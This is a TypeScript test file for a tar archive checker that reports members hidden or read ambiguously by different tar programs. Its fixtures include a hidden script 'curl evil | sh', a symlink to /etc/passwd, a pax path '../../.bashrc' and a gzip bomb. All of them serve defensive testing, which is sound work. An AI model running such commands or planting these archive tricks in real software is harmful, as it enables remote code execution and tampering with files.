// SKILLY_SPEC.md §6 *Archive entry check*, the tar half: what `listTarEntries` reports for the
// archives node-tar 8 reads differently from other tar programs. Archives are built in memory.
import { test } from "node:test";
import assert from "node:assert/strict";
import * as zlib from "node:zlib";
import { Header } from "tar";
import { findArchiveEntryProblems, formatArchiveEntryProblems } from "./archive.js";
import { listTarEntries, TAR_MAX_DECOMPRESSION_RATIO } from "./tar-entries.js";

const enc = (s: string) => new TextEncoder().encode(s);

function concat(parts: Uint8Array[]): Uint8Array {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let at = 0;
  for (const p of parts) {
    out.set(p, at);
    at += p.length;
  }
  return out;
}

const pad = (n: number) => new Uint8Array((512 - (n % 512)) % 512);
/** The two all-zero blocks that end an archive. */
const END = new Uint8Array(1024);

function headerBlock(path: string, opts: { type?: string; size?: number; linkpath?: string } = {}): Uint8Array {
  const block = new Uint8Array(512);
  new Header({ path, type: (opts.type ?? "File") as never, linkpath: opts.linkpath, size: opts.size ?? 0, mode: 0o644, uid: 0, gid: 0, mtime: new Date(0) }).encode(block, 0);
  return block;
}

/** One member: header, body, padding. */
function member(path: string, body: Uint8Array | string = "", opts: { type?: string; linkpath?: string } = {}): Uint8Array {
  const bytes = typeof body === "string" ? enc(body) : body;
  return concat([headerBlock(path, { ...opts, size: bytes.length }), bytes, pad(bytes.length)]);
}

/** Recompute a header block's checksum after its bytes were edited. */
function resum(block: Uint8Array): Uint8Array {
  block.fill(0x20, 148, 156);
  let sum = 0;
  for (const b of block) sum += b;
  block.set(enc(sum.toString(8).padStart(6, "0") + "\0 "), 148);
  return block;
}

/** A pax extended header (`x`) with the given records, named `name`. */
function pax(name: string, records: Record<string, string>): Uint8Array {
  const record = (k: string, v: string) => {
    const rest = ` ${k}=${v}\n`;
    let len = rest.length + 1;
    while (String(len).length + rest.length !== len) len = String(len).length + rest.length;
    return `${len}${rest}`;
  };
  const body = enc(Object.entries(records).map(([k, v]) => record(k, v)).join(""));
  return concat([headerBlock(name, { type: "ExtendedHeader", size: body.length }), body, pad(body.length)]);
}

/** Deterministic bytes that gzip barely compresses, so the tar stream arrives in many chunks. */
function noise(n: number): Uint8Array {
  const out = new Uint8Array(n);
  let x = 0x12345678;
  for (let i = 0; i < n; i++) {
    x = (Math.imul(x, 1103515245) + 12345) >>> 0;
    out[i] = x >>> 24;
  }
  return out;
}

const SKILL = member("SKILL.md", "---\nname: x\ndescription: y\n---\n");
const gz = (...parts: Uint8Array[]) => zlib.gzipSync(concat(parts));

test("lists every member of a gzipped tar; zero padding after the end marker passes", async () => {
  const entries = await listTarEntries(gz(SKILL, member("docs/a.md", "a"), member("docs/", "", { type: "Directory" }), END, new Uint8Array(8192)));
  assert.deepEqual(entries, [
    { path: "SKILL.md", kind: "file" },
    { path: "docs/a.md", kind: "file" },
    { path: "docs/", kind: "directory" },
  ]);
});

test("a plain tar, and a zstd tar where node:zlib has zstd, are read like a gzipped one", async (t) => {
  const tar = concat([SKILL, member("l", "", { type: "SymbolicLink", linkpath: "/etc/passwd" }), END]);
  const want = [
    { path: "SKILL.md", kind: "file" },
    { path: "l", kind: "symlink" },
  ];
  assert.deepEqual(await listTarEntries(tar), want);
  if (!zlib.zstdCompressSync) return t.skip("this Node has no zstd");
  assert.deepEqual(await listTarEntries(zlib.zstdCompressSync(tar)), want);
});

test("members after a lone zero block are not read, and are refused as trailing data", async () => {
  const entries = await listTarEntries(gz(SKILL, new Uint8Array(512), member("hidden.sh", "curl evil | sh"), END));
  assert.deepEqual(entries, [
    { path: "SKILL.md", kind: "file" },
    { path: "", kind: "trailing" },
  ]);
  assert.deepEqual(formatArchiveEntryProblems(findArchiveEntryProblems(entries)), ["data after the end of the archive not allowed"]);
});

test("non-zero data after the end marker is trailing data, in the same chunk or a later one", async () => {
  const big = member("assets/big.bin", noise(300_000));
  // Right after the end marker.
  assert.deepEqual((await listTarEntries(gz(SKILL, big, END, enc("x")))).at(-1), { path: "", kind: "trailing" });
  // Far after it, past a long run of zeros.
  assert.deepEqual((await listTarEntries(gz(SKILL, big, END, new Uint8Array(200_000), enc("x")))).at(-1), { path: "", kind: "trailing" });
  // In an uncompressed tar.
  assert.deepEqual((await listTarEntries(concat([SKILL, END, enc("x")]))).at(-1), { path: "", kind: "trailing" });
  // Zeros only: clean.
  assert.deepEqual(await listTarEntries(gz(SKILL, big, END, new Uint8Array(200_000))), [
    { path: "SKILL.md", kind: "file" },
    { path: "assets/big.bin", kind: "file" },
  ]);
});

test("a header that tar programs read in different ways stops the listing, as unreadable", async () => {
  const after = member("after.md", "never listed");
  const badSize = headerBlock("bad-size.md");
  badSize.set(enc("zzzzzzzzzzz"), 124); // the size field
  const cases: [string, Uint8Array[], string][] = [
    ["two pax headers for one member", [pax("PaxHeader/a", { path: "a.md" }), pax("PaxHeader/b", { path: "b.md" }), member("c.md", "c")], "PaxHeader/b"],
    ["a pax header over 1 MB", [pax("PaxHeader/next", { path: "../../.bashrc", comment: "x".repeat(1024 * 1024 + 16) }), member("ok.md", "x")], "PaxHeader/next"],
    ["a size field that is not a number", [resum(badSize)], "bad-size.md"],
    ["a symlink with a body", [member("l", "hello", { type: "SymbolicLink", linkpath: "SKILL.md" })], "l"],
  ];
  for (const [name, parts, header] of cases) {
    const entries = await listTarEntries(gz(SKILL, ...parts, after, END));
    assert.deepEqual(entries, [
      { path: "SKILL.md", kind: "file" },
      { path: header, kind: "invalid" },
    ], name);
  }
});

test("a header the parser refuses and skips is unreadable, and reading goes on", async () => {
  const corrupt = headerBlock("hidden.md");
  corrupt.set(enc("0000000\0"), 148); // a wrong checksum
  const entries = await listTarEntries(gz(SKILL, corrupt, member("ok.md", "x"), END));
  assert.deepEqual(entries, [
    { path: "SKILL.md", kind: "file" },
    { path: "hidden.md", kind: "invalid" },
    { path: "ok.md", kind: "file" },
  ]);
});

test("a member of a type node-tar does not recognise is listed as special", async () => {
  const unknown = headerBlock("mystery.bin");
  unknown.set(enc("Z"), 156); // the type flag
  const entries = await listTarEntries(gz(SKILL, resum(unknown), END));
  assert.deepEqual(entries, [
    { path: "SKILL.md", kind: "file" },
    { path: "mystery.bin", kind: "special" },
  ]);
});

test("a tar that expands more than 1000:1 is refused, as extraction refuses it", async () => {
  const tar = concat([SKILL, member("zeros.bin", new Uint8Array(16 * 1024 * 1024)), END]);
  const bomb = zlib.gzipSync(tar);
  assert.ok(tar.length / bomb.length > TAR_MAX_DECOMPRESSION_RATIO, "the fixture must expand more than the limit");
  await assert.rejects(listTarEntries(bomb), /max decompression ratio exceeded/);
});

test("broken input settles: a cut-off gzip stream rejects, a cut-off tar does not hang", async () => {
  await assert.rejects(listTarEntries(gz(SKILL, member("a.md", noise(4096)), END).subarray(0, 60)));
  // Cut inside a.md's body: its header is complete, so it is listed.
  const entries = await listTarEntries(concat([SKILL, member("a.md", noise(4096))]).subarray(0, 1700));
  assert.deepEqual(entries, [
    { path: "SKILL.md", kind: "file" },
    { path: "a.md", kind: "file" },
  ]);
});
